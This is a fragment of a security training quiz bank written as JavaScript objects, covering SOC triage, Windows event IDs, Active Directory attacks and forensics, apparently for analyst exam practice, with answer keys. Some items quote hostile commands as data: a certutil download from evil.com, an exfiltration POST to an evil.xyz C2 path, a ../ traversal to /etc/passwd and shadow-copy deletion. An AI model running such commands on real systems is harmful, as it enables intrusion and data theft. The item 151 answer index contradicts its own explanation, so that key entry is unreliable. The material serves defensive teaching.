  {id:91,cat:"soc_l1",diff:"basic",q:"What does alert triage mean?",opts:["Writing new detection rules","Reviewing an alert to determine real vs. false positive, assess severity, decide next action","Blocking an IP in the firewall","Deleting old log data"],ans:1,exp:"Triage: review the alert, gather context, determine if it's real or a false positive, assess severity, decide next steps."},
  {id:92,cat:"soc_l1",diff:"basic",q:"Windows Event ID 4625 indicates:",opts:["Successful logon","Failed logon attempt","Account locked out","Privilege assigned"],ans:1,exp:"4625 = failed logon. Multiple 4625s from same source in a short window = brute-force pattern."},
  {id:93,cat:"soc_l1",diff:"basic",q:"What does EDR stand for?",opts:["Event Detection and Response","Endpoint Detection and Response — monitors endpoint activity and enables investigation","Enterprise Defense Reporting","Encrypted Data Repository"],ans:1,exp:"EDR records all endpoint activity (processes, files, registry, network connections) in real time, enabling advanced threat detection and forensic investigation."},
  {id:94,cat:"soc_l1",diff:"basic",q:"What is escalation in SOC operations?",opts:["Blocking a suspicious IP","Passing an alert to a higher-tier analyst with full context when it exceeds L1 scope","Deleting a false positive","Sending a breach notification to regulators"],ans:1,exp:"Escalation hands off to L2/L3 when the incident exceeds L1 scope. Must include all gathered context to avoid duplicate work."},
  {id:95,cat:"soc_l1",diff:"basic",q:"Windows Event ID 1102 indicates:",opts:["New process created","New service installed","Audit log cleared — a major red flag","User logged off"],ans:2,exp:"Event 1102 = security audit log cleared. Attackers clear logs to destroy evidence. This should always trigger immediate investigation."},
  {id:96,cat:"soc_l1",diff:"basic",q:"What is the NIST SP 800-61 incident response lifecycle?",opts:["Plan, Protect, Detect, Respond","Preparation → Detection & Analysis → Containment/Eradication/Recovery → Post-Incident","Identify, Protect, Detect, Respond, Recover","Detect, Analyze, Contain, Eradicate only"],ans:1,exp:"NIST 800-61: (1) Preparation, (2) Detection & Analysis, (3) Containment/Eradication/Recovery, (4) Post-Incident Activity."},
  {id:97,cat:"soc_l1",diff:"basic",q:"What does 'dwell time' mean?",opts:["Alert response time","How long an attacker remains undetected after initial compromise","Time for SIEM to process logs","How long a vulnerability stays unpatched"],ans:1,exp:"Dwell time is the gap between compromise and detection. Longer dwell = more damage. Industry average was historically weeks to months."},
  {id:98,cat:"soc_l1",diff:"basic",q:"What is alert fatigue?",opts:["Physical exhaustion from night shifts","Analysts dismissing alerts without investigation due to overwhelming false-positive volume","SIEM slowing under rule load","Email inbox overload from alerts"],ans:1,exp:"Alert fatigue: high false-positive volume causes analysts to dismiss alerts habitually — letting real threats slip through."},
  {id:99,cat:"soc_l1",diff:"basic",q:"What is containment in incident response?",opts:["Deleting all malware files","Stopping spread to limit damage while preserving evidence","Notifying all affected users","Shutting down the entire network"],ans:1,exp:"Containment stops the incident from spreading. Short-term: isolate host. Long-term: block IPs, patch. Preserve evidence throughout."},
  {id:100,cat:"soc_l1",diff:"basic",q:"What is threat hunting?",opts:["Scanning the internet for threat actors","Proactively searching networks and endpoints for threats that evaded automated detection","Investigating SIEM-generated alerts","Responding to active incidents"],ans:1,exp:"Threat hunting is proactive — analysts use TTPs as hypotheses and search for evidence before alerts fire. Finds what SIEM rules miss."},

  // ── SOC L1 INTERMEDIATE ──
  {id:101,cat:"soc_l1",diff:"intermediate",q:"50 failed logins followed by 1 success from the same account in 2 minutes. What is this?",opts:["Normal — user forgot their password","Successful brute-force attack — account likely compromised","Scheduled task authentication","Domain controller replication"],ans:1,exp:"Multiple failures → success = classic brute-force success pattern. Lock account, reset password, review all post-compromise activity."},
  {id:102,cat:"soc_l1",diff:"intermediate",q:"Windows Event ID 4698 indicates:",opts:["Successful logon","Failed authentication","Scheduled task created — common persistence mechanism","New service installed"],ans:2,exp:"4698 = scheduled task created. Attackers create scheduled tasks for persistence (T1053.005). Any unexpected scheduled task should be investigated."},
  {id:103,cat:"soc_l1",diff:"intermediate",q:"Outbound traffic to a known malicious IP on port 443. What threat is most likely?",opts:["Port scanning","C2 (Command and Control) communication","SQL injection attempt","DNS tunneling"],ans:1,exp:"Outbound HTTPS to a known malicious IP = C2 communication. Malware using HTTPS blends with normal web traffic."},
  {id:104,cat:"soc_l1",diff:"intermediate",q:"What is lateral movement?",opts:["Moving data to external storage","An attacker moving from one compromised internal system to reach other internal targets","The initial entry into a network","Privilege escalation to admin rights"],ans:1,exp:"Lateral movement: attacker moves through the internal network using PtH, RDP, WMI, or PsExec to reach higher-value targets."},
  {id:105,cat:"soc_l1",diff:"intermediate",q:"Word.exe spawns PowerShell.exe with -EncodedCommand. What is this?",opts:["Normal macro functionality","Suspicious macro-based malware: T1566.001 (Phishing) + T1059.001 (PowerShell) — escalate immediately","Expected during Office updates","System diagnostic activity"],ans:1,exp:"Office spawning PowerShell = classic macro malware delivery. ATT&CK: T1566 (Phishing) → T1204 (User Execution) → T1059.001 (PowerShell). Escalate and isolate."},
  {id:106,cat:"soc_l1",diff:"intermediate",q:"Windows Event ID 4688 records:",opts:["User account creation","Failed logon","New process created with full command line","Scheduled task execution"],ans:2,exp:"4688 = new process created. Critical for detecting malware execution. With process creation auditing enabled, captures the full command line."},
  {id:107,cat:"soc_l1",diff:"intermediate",q:"What does Event ID 4672 indicate?",opts:["Standard user logon","Special privileges assigned at logon (e.g., SeDebugPrivilege)","Failed privilege escalation","Domain admin logged off"],ans:1,exp:"4672 fires when a logon is assigned sensitive privileges. SeDebugPrivilege on a non-admin account = Mimikatz or similar tool."},
  {id:108,cat:"soc_l1",diff:"intermediate",q:"What is impossible travel in UEBA?",opts:["User accessing systems without permission","Two authentications from geographically distant locations within a physically impossible timeframe","Login at unusual time","Service account used for interactive login"],ans:1,exp:"Impossible travel: user authenticates from London and Tokyo within 30 minutes. Strong indicator of credential compromise or VPN/proxy use."},
  {id:109,cat:"soc_l1",diff:"intermediate",q:"What does 'certutil.exe -urlcache -f http://evil.com/x.exe' indicate?",opts:["Windows certificate update","A LOLBin abuse — certutil downloading a remote payload (T1105)","Normal software deployment","A legitimate backup operation"],ans:1,exp:"certutil -urlcache -f is a classic LOLBin download technique. certutil making outbound HTTP connections is highly suspicious."},
  {id:110,cat:"soc_l1",diff:"intermediate",q:"High NXDOMAIN (non-existent domain) responses from one host. What does this suggest?",opts:["DNS server overloaded","DGA malware making C2 lookups — most generated domains don't resolve","DNS misconfiguration","Firewall blocking all external DNS"],ans:1,exp:"DGA malware generates thousands of random domain names until one resolves to active C2. High NXDOMAIN rate from a single host = active DGA malware."},
  {id:111,cat:"soc_l1",diff:"intermediate",q:"What does SOAR stand for and what does it do?",opts:["Security Operations Alert Routing — routes alerts to analysts","Security Orchestration, Automation and Response — automates triage, enrichment, and response playbooks","Security Overview and Risk Assessment — scores organization risk","System Operations and Reporting — generates compliance reports"],ans:1,exp:"SOAR automates repetitive SOC tasks: alert enrichment, IOC lookups, ticket creation, and response actions using playbooks."},
  {id:112,cat:"soc_l1",diff:"intermediate",q:"What is the difference between an IOC and an IOA?",opts:["IOC is behavioral; IOA is artifact-based","IOC = forensic evidence of past breach; IOA = behavioral evidence of an active or in-progress attack","They are identical terms","IOC is for L1; IOA is for L3"],ans:1,exp:"IOC: artifact proving breach occurred (IP, hash). IOA: behavioral pattern showing attack in progress (process chains, privilege abuse). IOAs are more proactive."},
  {id:113,cat:"soc_l1",diff:"intermediate",q:"LDAP queries from a workstation enumerating all AD objects. What is this?",opts:["Normal domain authentication","Active Directory enumeration — likely BloodHound/ADFind recon","Scheduled Group Policy refresh","Windows Update"],ans:1,exp:"Bulk LDAP enumeration of AD objects = recon phase. Tools like BloodHound and ADFind map AD structure to find attack paths to Domain Admin."},
  {id:114,cat:"soc_l1",diff:"intermediate",q:"What does GDPR require when a personal data breach is discovered?",opts:["Notify affected individuals within 24 hours","Report to supervisory authority within 72 hours if it poses risk to individuals","Publish a public notice within 7 days","Notify only if more than 1000 people are affected"],ans:1,exp:"GDPR Article 33: notify supervisory authority within 72 hours if breach poses risk to individuals. Article 34: notify individuals for high-risk breaches."},
  {id:115,cat:"soc_l1",diff:"intermediate",q:"Massive outbound data transfer to unknown external IP at 3 AM. What is this?",opts:["Scheduled cloud backup (benign)","Potential data exfiltration — large off-hours outbound transfer to unknown destination requires immediate investigation","Normal CDN prefetching","Windows Update downloading patches"],ans:1,exp:"Off-hours bulk data to unknown external IP = classic exfiltration pattern. Investigate source host, data type, destination reputation. Contain if confirmed."},

  // ── SOC L2 INTERMEDIATE ──
  {id:116,cat:"soc_l2",diff:"intermediate",q:"What is Pass-the-Hash (PtH)?",opts:["Cracking password hashes offline with GPU","Using a captured NTLM hash to authenticate without knowing the plaintext password","Passing a hash through a proxy for obfuscation","Encrypting lateral movement traffic with a hash"],ans:1,exp:"PtH uses a stolen NTLM hash directly for NTLM authentication — no need to crack it. Detected via Event 4648 and anomalous NTLM lateral movement."},
  {id:117,cat:"soc_l2",diff:"intermediate",q:"What is Kerberoasting?",opts:["Flooding the DC with auth requests","Requesting TGS tickets for service accounts and cracking them offline","Forging a TGT using the KRBTGT hash","Intercepting Kerberos tickets in transit"],ans:1,exp:"Kerberoasting requests TGS tickets for SPNs and cracks the RC4-encrypted tickets offline. Detected via multiple Event 4769 with RC4 encryption type."},
  {id:118,cat:"soc_l2",diff:"intermediate",q:"What is a Golden Ticket attack?",opts:["Bypassing WAF rules with special headers","Forging a Kerberos TGT using the KRBTGT hash, granting unlimited domain access indefinitely","Stealing an OAuth token for cloud access","Replaying a session cookie"],ans:1,exp:"Golden Ticket = forged Kerberos TGT using KRBTGT hash. Grants access to any domain resource. Requires prior KRBTGT hash compromise."},
  {id:119,cat:"soc_l2",diff:"intermediate",q:"What does vssadmin delete shadows do for ransomware?",opts:["Deletes temp files for disk space","Removes Windows Volume Shadow Copies to prevent file recovery after encryption","Disables Windows shadow mode for VMs","Removes old Windows Update backups"],ans:1,exp:"Ransomware deletes VSS backups so victims can't restore files without paying. Always look for vssadmin delete shadows in ransomware incidents."},
  {id:120,cat:"soc_l2",diff:"intermediate",q:"What is process hollowing?",opts:["Deleting a running process to hide malware","Spawning a legitimate process in suspended state, replacing its memory with malicious code, then resuming","Injecting a DLL into a running process","Creating a fake process mimicking a system process name"],ans:1,exp:"Process hollowing (RunPE): creates a legitimate process SUSPENDED, replaces its memory with malicious code, resumes — hiding malware inside a trusted process."},
  {id:121,cat:"soc_l2",diff:"intermediate",q:"What does Volatility's 'malfind' plugin find?",opts:["pslist anomalies","Executable memory regions not backed by any file on disk — indicating shellcode or injected code","All loaded network connections","DLLs with mismatched digital signatures"],ans:1,exp:"malfind identifies private memory regions marked executable but not mapped to a file — hallmark of shellcode injection, reflective DLL loading, or unpacked malware."},
  {id:122,cat:"soc_l2",diff:"intermediate",q:"What is DLL sideloading?",opts:["Loading multiple DLLs simultaneously","Tricking a legitimate app into loading a malicious DLL by placing it earlier in the DLL search path","Injecting DLL code into a running process","Downloading DLLs from a remote server at runtime"],ans:1,exp:"DLL sideloading exploits Windows DLL search order — a signed legitimate app loads a malicious DLL if placed in the right path. Evades AV since the host app is trusted."},
  {id:123,cat:"soc_l2",diff:"intermediate",q:"What is BloodHound used for?",opts:["Network packet capture","Mapping Active Directory attack paths and privilege escalation routes using graph analysis","Scanning endpoints for malware","Simulating phishing campaigns"],ans:1,exp:"BloodHound maps AD relationships (users, groups, ACLs, GPOs) to visualize attack paths to Domain Admin. Defenders use it to find and close escalation paths."},
  {id:124,cat:"soc_l2",diff:"intermediate",q:"What does DCSync do?",opts:["Sync domain controller clocks","Use AD replication APIs to request password hashes from a DC without running code on it","Dump the DC's event logs remotely","Mirror a DC's filesystem to an attacker server"],ans:1,exp:"DCSync abuses AD replication — an account with Replicating Directory Changes rights can request any account's hash from the DC, enabling Golden Ticket creation."},
  {id:125,cat:"soc_l2",diff:"intermediate",q:"What is UEBA and what threat does it detect?",opts:["A SIEM platform for enterprises only","Behavioral analytics establishing baselines and alerting on anomalous deviations — detects insider threats and compromised accounts","A vulnerability scanner for user accounts","A compliance reporting tool"],ans:1,exp:"UEBA (User Entity Behavior Analytics) uses ML to baseline behavior and alert on anomalies: impossible travel, off-hours access, unusual data volume. Detects what rules miss."},
  {id:126,cat:"soc_l2",diff:"intermediate",q:"What does Windows Event ID 7045 indicate?",opts:["Scheduled task created","A new service installed — common persistence and lateral movement indicator","User account added to admin group","Software package installed via Windows Update"],ans:1,exp:"7045 = new service installed. PsExec creates a service. Attackers install malicious services for persistence. Suspicious names or paths need immediate investigation."},
  {id:127,cat:"soc_l2",diff:"intermediate",q:"What is AS-REP Roasting?",opts:["Requesting TGS tickets for service accounts","Cracking TGT hashes from accounts with Kerberos pre-authentication disabled","Forging tickets using KRBTGT hash","Intercepting Kerberos traffic via ARP spoofing"],ans:1,exp:"AS-REP Roasting targets accounts with pre-auth disabled. KDC returns an encrypted AS-REP crackable offline. Detected via Event 4768 with pre-auth type 0."},
  {id:128,cat:"soc_l2",diff:"intermediate",q:"What is timestomping?",opts:["Adding timestamps to forensic logs","Modifying a file's MAC timestamps to confuse forensic timeline analysis","Synchronizing system clocks to cover attack timing","Deleting timestamped SIEM entries"],ans:1,exp:"Timestomping (T1070.006) modifies NTFS MAC timestamps to make malware look older or match legitimate files. Detected by comparing $STANDARD_INFORMATION vs $FILE_NAME timestamps."},
  {id:129,cat:"soc_l2",diff:"intermediate",q:"What does Sysmon Event ID 1 capture beyond native Windows 4688?",opts:["Parent process name only","Full command line, process GUID, image hash (MD5/SHA256), and parent command line","Network connections initiated by the process","DLLs loaded by the process"],ans:1,exp:"Sysmon Event 1 adds: full command line, current directory, image hash (SHA256), process GUID, and parent command line — critical context missing from basic 4688."},
  {id:130,cat:"soc_l2",diff:"intermediate",q:"What is the USN Journal in Windows forensics?",opts:["USB device serial number registry","A file system change journal recording file creation, modification, deletion, and renaming","User session log for login activity","Update sequence log for Windows patches"],ans:1,exp:"USN Journal records file system changes. Forensic analysts use it to reconstruct file activity timelines even after files are deleted."},

  // ── SOC L2 ADVANCED ──
  {id:131,cat:"soc_l2",diff:"advanced",q:"What is Credential Guard and what does it prevent?",opts:["A Windows Defender feature scanning credential stores","VBS isolates LSASS in a separate VM trust level, preventing NTLM hash and Kerberos ticket extraction even with SYSTEM access","A GPO enforcing strong password complexity","A firewall module protecting authentication traffic"],ans:1,exp:"Credential Guard uses VBS to run LSASS in an isolated virtual container. Even SYSTEM can't access it. Attackers bypass via BYOVD (kernel driver exploitation)."},
  {id:132,cat:"soc_l2",diff:"advanced",q:"What is a Golden Ticket vs Silver Ticket difference?",opts:["Golden forges a TGS; Silver forges a TGT","Golden forges a TGT using KRBTGT hash (domain-wide access); Silver forges a TGS for a specific service using the service account hash","Silver requires domain admin; Golden needs only user credentials","They are the same attack"],ans:1,exp:"Golden Ticket: forged TGT from KRBTGT hash = domain-wide access. Silver Ticket: forged TGS for specific service = targeted, harder to detect."},
  {id:133,cat:"soc_l2",diff:"advanced",q:"What is AMSI and why do attackers bypass it?",opts:["Active Memory Security Interface — scans kernel drivers","Antimalware Scan Interface — hooks scripting engines to scan content before execution; bypassing it allows malicious scripts to run without AV scanning","Advanced Malware Signature Infrastructure — stores signature databases","Application Module Signing Interface — validates code signatures"],ans:1,exp:"AMSI hooks PowerShell, VBScript, JS. Bypassing it (patching amsi.dll in memory) lets malicious scripts execute unscanned. A key defense evasion technique."},
  {id:134,cat:"soc_l2",diff:"advanced",q:"What is reflective DLL injection?",opts:["Loading a DLL from a network share","A DLL with a custom loader that maps itself into memory without touching disk — evades file-based detection","Reflecting IDS signatures back to the attacker","DLL hijacking via PATH manipulation"],ans:1,exp:"Reflective DLL injection embeds a loader in the DLL itself. It loads directly from memory — no file on disk. Bypasses signature-based AV and forensic file analysis."},
  {id:135,cat:"soc_l2",diff:"advanced",q:"What is a DCShadow attack?",opts:["Creating a shadow copy of NTDS.dit","Registering a rogue DC to replicate malicious AD changes (new accounts, SID history) to real DCs, bypassing security monitoring","Sniffing DC replication for password hashes","Injecting malware into DC via print spooler"],ans:1,exp:"DCShadow (Mimikatz) registers a temporary rogue DC and uses AD replication to push changes bypassing standard audit logs."},
  {id:136,cat:"soc_l2",diff:"advanced",q:"What does TLP:AMBER mean in threat intelligence sharing?",opts:["Intelligence is public and freely shareable","Share only with members of the recipient organization on need-to-know basis — not publicly","Intelligence for named recipients only — no further sharing","No restrictions on sharing"],ans:1,exp:"TLP:AMBER = share within org and clients on need-to-know. TLP:RED = named recipients only. TLP:CLEAR = public."},
  {id:137,cat:"soc_l2",diff:"advanced",q:"What is the significance of the NTDS.dit file?",opts:["A Windows DLL for NTLM auth functions","The Active Directory database containing all domain accounts, password hashes, and group memberships — the crown jewel for attackers","A DC configuration file","A Windows registry hive for local credentials"],ans:1,exp:"NTDS.dit contains every domain account's NTLM hash. Extracting it (VSS, ntdsutil, DCSync) gives all domain credentials. Stored on DC, requires high privileges to access."},
  {id:138,cat:"soc_l2",diff:"advanced",q:"What is AD CS abuse (ESC1 attack path)?",opts:["Exploiting weak cert templates to enroll for certs with alternate SANs, authenticating as any domain user or admin","Stealing SSL certs to decrypt HTTPS","Using AD CS to forge Kerberos tickets","Abusing CRL to lock out domain admins"],ans:0,exp:"ESC1: misconfigured cert templates allow low-privilege users to enroll with arbitrary SANs — effectively authenticating as Domain Admin without knowing their password."},
  {id:139,cat:"soc_l2",diff:"advanced",q:"What is LLMNR/NBT-NS poisoning?",opts:["Poisoning internal DNS cache","Responding to Windows name resolution broadcasts with attacker IP to capture NTLM hashes","Injecting NetBIOS frames to crash workstations","ARP-based broadcast domain flooding"],ans:1,exp:"Responder intercepts LLMNR/NBT-NS broadcasts (Windows fallback name resolution) and responds with its IP, capturing NTLM auth attempts for offline cracking or NTLM relay."},
  {id:140,cat:"soc_l2",diff:"advanced",q:"What is a beaconing pattern and how is it detected?",opts:["Malware deleting its own files after execution","Regular, periodic outbound connections from malware to a C2 server","A sequential port scan","Log entries from a misconfigured firewall"],ans:1,exp:"Beaconing = regular periodic C2 connections. Detected by NetFlow/proxy analysis: consistent intervals, consistent byte sizes, connections to newly registered or suspicious domains."},

  // ── SCENARIO: SOC L1 INTERMEDIATE ──
  {id:141,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: A user reports clicking a suspicious email link at 14:23. Your proxy logs show: 14:24 GET http://evil.xyz/doc.htm, then 14:25 POST http://evil.xyz/c2/upload (1.2MB). What happened?",opts:["The user browsed to a legitimate site and uploaded a file","Drive-by download delivered malware that immediately exfiltrated data — isolate the host and check for running processes","The proxy blocked both requests — no action needed","This is normal browser telemetry"],ans:1,exp:"Click → drive-by download (GET doc.htm) → malware executed → immediate data exfiltration (POST 1.2MB to C2). Isolate host, capture memory, check Event 4688 for launched processes, escalate to L2."},
  {id:142,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: SIEM fires 'Admin account logged in from external IP 185.x.x.x via VPN at 03:00'. The admin is on PTO. What is your priority action?",opts:["Wait until business hours to confirm with the admin","Immediately disable the VPN session and admin account, escalate — this is a compromised credential incident","Send an email to the admin asking if they're working","Log the event and monitor for further activity"],ans:1,exp:"Admin on PTO + 3AM + external IP = compromised credential. Immediately disable the VPN session and account. Escalate. Don't wait — every minute of access is damage."},
  {id:143,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: EDR alerts 'lsass.exe accessed by procdump.exe with SeDebugPrivilege'. What technique is being used?",opts:["Normal Windows memory management","OS Credential Dumping (T1003.001) — LSASS memory being captured with ProcDump to extract password hashes","Scheduled backup of system state","Memory diagnostic scan"],ans:1,exp:"procdump.exe targeting lsass.exe = T1003.001 credential dumping. Attacker is extracting NTLM hashes/Kerberos tickets. Isolate host, change all passwords, check for lateral movement."},
  {id:144,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: Firewall logs show a workstation making HTTP requests every 300 seconds exactly to the same IP, 100 bytes each time. The domain was registered 2 days ago. What is this?",opts:["Windows activation check","Scheduled application update","Malware C2 beaconing — consistent interval, small size, newly registered domain are classic indicators","Antivirus telemetry upload"],ans:2,exp:"Perfect 300-second intervals + tiny payload + newly registered domain = textbook C2 beaconing. Isolate the workstation, block the IP/domain, check EDR for the process making these calls."},
  {id:145,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: You see Event 4720 (account created) at 02:00, then Event 4728 (user added to Administrators) at 02:01, all under the SYSTEM account. What is happening?",opts:["Routine IT provisioning via automation","Attacker persistence — unauthorized admin account created in the middle of the night","Domain controller replication artifact","Windows Defender account for isolated scanning"],ans:1,exp:"2AM unauthorized account creation + immediate admin group addition under SYSTEM = attacker establishing persistence. Disable the account, investigate how SYSTEM was achieved, check lateral movement."},

  // ── SCENARIO: SOC L2 INTERMEDIATE ──
  {id:146,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: Memory forensics shows cmd.exe running under svchost.exe (PID 844). svchost.exe has 3 network connections to external IPs. Its parent is services.exe — correct. But cmd.exe's parent should not be svchost.exe. What is the most likely technique?",opts:["Normal Windows service behavior","Process injection — attacker injected malicious code into svchost.exe which spawned cmd.exe","Memory corruption from a faulty driver","Windows Defender isolation sandbox"],ans:1,exp:"svchost.exe spawning cmd.exe = injected code. The attacker injected shellcode/DLL into svchost.exe and used it as a host for malicious activity including the cmd.exe spawn."},
  {id:147,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: Threat hunt query: PowerShell events where ScriptBlock text contains 'Invoke-Mimikatz' OR 'sekurlsa'. You get 3 hits on host WKSTN-042 at 09:17 yesterday. What is your response?",opts:["False positive — Invoke-Mimikatz is a legitimate tool name","This is a confirmed credential access incident. Isolate WKSTN-042, capture memory, check all logins from that host after 09:17 for lateral movement","Wait for more data before acting","Inform the user to uninstall the software"],ans:1,exp:"Invoke-Mimikatz/sekurlsa in Script Block Logs = confirmed credential dumping. Isolate immediately. Check Event 4769/4648 for post-09:17 lateral movement. All touched accounts need password resets."},
  {id:148,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: NetFlow shows 10GB egress from a file server to an external IP over 6 hours, using port 443. The destination IP has no threat intel hits. What do you do?",opts:["Ignore it — port 443 is normal HTTPS traffic","Investigate further: identify the process using 443, verify if the destination is a legitimate business partner, check the data type exfiltrated","Block the IP immediately without investigation","Alert the user on the file server to stop uploading files"],ans:1,exp:"10GB over 6 hours to an unknown external IP is suspicious even on 443. Use EDR to identify the process, check if the destination is a known service, use DNS history to assess age of the domain. Escalate if unexplained."},
  {id:149,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: A Sigma rule fires: 'Scheduled task created with base64 PowerShell in action field'. The task runs as SYSTEM at startup. What ATT&CK techniques are present?",opts:["T1053.005 (Scheduled Task) + T1059.001 (PowerShell) + T1027 (Obfuscation) = persistence + execution + evasion","T1566 (Phishing) only — this is initial access","T1078 (Valid Accounts) only","T1021 (Lateral Movement) + T1053.005 (Scheduled Task)"],ans:0,exp:"T1053.005 (persistence via scheduled task) + T1059.001 (PowerShell execution) + T1027 (base64 encoding for obfuscation) = attacker established persistent, obfuscated execution. Decode the base64, analyze payload, remove task."},
  {id:150,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: AD audit shows Account A (standard user) successfully called DS-Replication-Get-Changes on the domain controller at 11:45. No replication partner registered for Account A. What attack is this?",opts:["Normal AD replication health check","DCSync attack — Account A has been granted Replicating Directory Changes rights to pull password hashes from the DC","Kerberoasting against the DC account","AS-REP Roasting targeting privileged accounts"],ans:1,exp:"DS-Replication-Get-Changes by a non-DC account = DCSync. The account was granted replication rights to pull NTLM hashes. Revoke rights, reset KRBTGT twice, check for Golden Ticket use."},

  // ── SCENARIO: SOC L2 ADVANCED ──
  {id:151,cat:"soc_l2",diff:"advanced",q:"SCENARIO: During IR, you find: (1) WKSTN-01 has a scheduled task running cobalt_beacon.exe. (2) WKSTN-01 has NTLM connections to 8 hosts. (3) Those 8 hosts all have new services named 'WindowsUpdate' installed. What phase of the kill chain are you in?",opts:["Reconnaissance — attacker is still gathering information","Actions on Objectives — ransomware is about to deploy","Lateral Movement + Persistence — attacker has spread and established persistence on 9 hosts","Initial Access — this is the first intrusion indicator"],ans:1,exp:"Cobalt Strike beacon (C2) + NTLM lateral movement + remote service installation = Lateral Movement + Persistence phases. Attacker is staged. Expect imminent Actions on Objectives (ransomware/exfiltration). Isolate all 9 hosts simultaneously."},
  {id:152,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Volatility analysis of a memory dump shows: process 'svchost.exe' (PID 3892) with no parent process, 2 memory regions with RWX permissions, no loaded modules, and network connections to 185.x.x.x:443. What is the most likely finding?",opts:["A legitimate orphaned service process","A memory-only implant (shellcode/reflective DLL injection) — the RWX regions with no disk backing confirm code running only in memory","Normal svchost.exe with a UI thread","A Windows Defender scanning artifact"],ans:1,exp:"No parent + RWX private memory + no modules + C2 connections = fileless malware injection into svchost.exe. The RWX regions detected by malfind contain the payload. Dump them with Volatility for analysis."},
  {id:153,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Event 4769 fires 200 times in 5 minutes — all requesting TGS tickets with EncryptionType 0x17 (RC4) for various service accounts. What attack is occurring?",opts:["Normal Kerberos authentication under load","Kerberoasting attack — bulk TGS requests with RC4 encryption to enable offline cracking of service account passwords","A Golden Ticket being used across services","DC replication generating TGS events"],ans:1,exp:"200 × Event 4769 with RC4 (0x17) for various SPNs = Kerberoasting. Attacker is harvesting service ticket hashes for offline cracking. Identify the requesting account, isolate it, rotate all service account passwords."},
  {id:154,cat:"soc_l2",diff:"advanced",q:"SCENARIO: A user's workstation Amcache.hve shows 'mimikatz.exe' executed at 14:30, but Prefetch shows no mimikatz.exe file. EDR shows the process but no matching disk artifact. What does this tell you?",opts:["Amcache data is corrupted — ignore it","Mimikatz was executed from memory only (reflective load or packed) — no file on disk because it never touched the filesystem","The EDR missed the file","Mimikatz was deleted before the incident was discovered"],ans:1,exp:"Amcache records execution but no disk artifact = fileless execution (e.g., reflective load via PowerShell, Cobalt Strike execute-assembly, or packed loader). The binary never existed as a standalone file on disk."},
  {id:155,cat:"soc_l2",diff:"advanced",q:"SCENARIO: You're hunting for BYOVD activity. What registry key and event combination would indicate a vulnerable driver was loaded?",opts:["HKLM\\SYSTEM\\CurrentControlSet\\Services + Event 7045 (service install) for a known vulnerable driver name or hash","HKCU\\SOFTWARE\\Run + Event 4698 (scheduled task)","HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Run + Event 4720","Event 4688 showing cmd.exe spawning with the driver name as argument"],ans:0,exp:"BYOVD loads a driver as a service. Event 7045 (service install) + driver name/hash matching known vulnerable drivers (e.g., RTCore64.sys, DBUtil_2_3.sys) in the registry = BYOVD. Check for subsequent EDR/AV process terminations."},

  // ── NEW BATCH: Additional Questions ──
  {id:156,cat:"networking",diff:"basic",q:"What is the purpose of a network socket?",opts:["A physical port on a switch","IP address + port number + protocol identifying a communication endpoint","A virtual network interface","A firewall rule entry"],ans:1,exp:"A socket = IP + port + protocol (e.g., 192.168.1.1:443/TCP). Applications communicate through sockets. A TCP connection is defined by a pair of sockets."},
  {id:157,cat:"networking",diff:"basic",q:"What does TTL (Time To Live) do in an IP packet?",opts:["Specifies how long a DNS record is cached","Limits how many router hops a packet can traverse before being discarded","Indicates packet priority","Specifies the packet's lifetime in seconds"],ans:1,exp:"TTL prevents infinite routing loops. Each router decrements TTL by 1. At 0 the packet is discarded and ICMP Time Exceeded is sent back."},
  {id:158,cat:"networking",diff:"intermediate",q:"What is HSRP used for?",opts:["Hostname resolution across VLANs","Hot Standby Router Protocol — provides gateway redundancy using a shared virtual IP","High Speed Routing Protocol for WAN","Host Security Routing for encrypted gateway traffic"],ans:1,exp:"HSRP (Cisco) provides first-hop redundancy. Multiple routers share a virtual IP as default gateway. If the active router fails, the standby takes over automatically."},
  {id:159,cat:"networking",diff:"intermediate",q:"What is link aggregation (LACP) used for?",opts:["Compressing data on high-speed links","Bonding multiple physical links into one logical link for increased bandwidth and redundancy","Prioritizing traffic types","Encrypting all traffic between switches"],ans:1,exp:"LACP (802.3ad) bonds multiple physical interfaces for both bandwidth increase and redundancy. A single link failure doesn't drop the logical channel."},
  {id:160,cat:"cybersecurity",diff:"intermediate",q:"What is a directory traversal attack?",opts:["Scanning a web server's directory listing","Using ../ sequences in URLs to access files outside the intended web root","Brute-forcing directory names","Enumerating subdomains"],ans:1,exp:"Directory traversal uses ../ to escape the web root. /../../../etc/passwd exposes sensitive files. Mitigated by input validation and server-side path canonicalization."},
  {id:161,cat:"cybersecurity",diff:"intermediate",q:"What is the purpose of a WAF?",opts:["Encrypt web traffic","Monitor and filter HTTP traffic to protect web apps from common exploits like SQLi, XSS, and CSRF","Provide VPN access","Scan endpoints for malware"],ans:1,exp:"WAF (Web Application Firewall) monitors/filters HTTP/HTTPS, blocking OWASP Top 10 attacks before they reach the application layer."},
  {id:162,cat:"cybersecurity",diff:"intermediate",q:"What is privilege escalation?",opts:["Creating a new privileged account","Gaining higher access rights than originally authorized — e.g., user → admin","Transferring admin rights to another user","A legitimate feature for temporary elevation"],ans:1,exp:"Privilege escalation exploits vulnerabilities or misconfigurations to gain elevated permissions. Vertical: user → admin. Horizontal: accessing another user's same-level resources."},
  {id:163,cat:"cybersecurity",diff:"intermediate",q:"What is the OWASP Top 10?",opts:["Top 10 most dangerous malware families","A ranked list of the 10 most critical web application security risks","The top 10 security certifications","Top 10 recommended firewall vendors"],ans:1,exp:"OWASP Top 10 is the industry-standard list of critical web app risks: Injection, Broken Auth, XSS, Insecure Deserialization, SSRF, etc. Updated regularly."},
  {id:164,cat:"cybersecurity",diff:"intermediate",q:"What is a business email compromise (BEC)?",opts:["Malware delivered via email attachments","Social engineering using spoofed or compromised executive email to authorize fraudulent financial transfers — no malware involved","A phishing campaign targeting all employees","Email-based DDoS"],ans:1,exp:"BEC impersonates executives (CEO/CFO) or vendors to trick employees into wiring money. FBI reports billions in losses annually. Pure social engineering — no malware."},
